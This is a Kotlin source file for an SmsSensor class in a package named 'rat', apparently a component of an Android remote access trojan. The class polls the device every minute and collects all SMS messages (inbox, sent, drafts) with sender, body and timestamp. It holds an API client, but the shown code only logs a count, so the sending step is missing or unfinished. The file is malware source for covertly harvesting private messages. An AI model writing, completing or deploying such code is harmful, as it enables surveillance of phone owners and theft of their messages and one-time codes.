package com.rudrax.rat.sensors

import android.content.Context
import android.database.Cursor
import android.provider.Telephony
import com.rudrax.rat.network.ApiClient
import com.rudrax.rat.network.SmsMessage
import kotlinx.coroutines.*
import java.text.SimpleDateFormat
import java.util.*

class SmsSensor(private val context: Context, private val apiClient: ApiClient) {
    
    private val scope = CoroutineScope(Dispatchers.IO)
    private var isRunning = false
    
    fun start() {
        isRunning = true
        scope.launch {
            while (isActive && isRunning) {
                syncSms()
                delay(60000)
            }
        }
    }
    
    fun stop() {
        isRunning = false
        scope.cancel()
    }
    
    private suspend fun syncSms() = withContext(Dispatchers.IO) {
        try {
            val cursor: Cursor? = context.contentResolver.query(
                Telephony.Sms.CONTENT_URI,
                arrayOf(
                    Telephony.Sms.ADDRESS,
                    Telephony.Sms.BODY,
                    Telephony.Sms.TYPE,
                    Telephony.Sms.DATE
                ),
                null,
                null,
                Telephony.Sms.DATE + " DESC"
            )
            
            val messages = mutableListOf<SmsMessage>()
            val sdf = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault())
            
            cursor?.use {
                while (it.moveToNext()) {
                    val address = it.getString(0) ?: continue
                    val body = it.getString(1) ?: ""
                    val type = when (it.getInt(2)) {
                        Telephony.Sms.MESSAGE_TYPE_INBOX -> "inbox"
                        Telephony.Sms.MESSAGE_TYPE_SENT -> "sent"
                        Telephony.Sms.MESSAGE_TYPE_DRAFT -> "draft"
                        else -> "unknown"
                    }
                    val date = it.getLong(3)
                    
                    messages.add(
                        SmsMessage(
                            address = address,
                            body = body,
                            type = type,
                            timestamp = sdf.format(Date(date))
                        )
                    )
                }
            }
            
            if (messages.isNotEmpty()) {
                android.util.Log.d("SmsSensor", "Synced ${messages.size} SMS messages")
            } else {
                android.util.Log.d("SmsSensor", "No SMS to sync")
            }
            
        } catch (e: Exception) {
            android.util.Log.e("SmsSensor", "Error syncing SMS", e)
        }
    }
}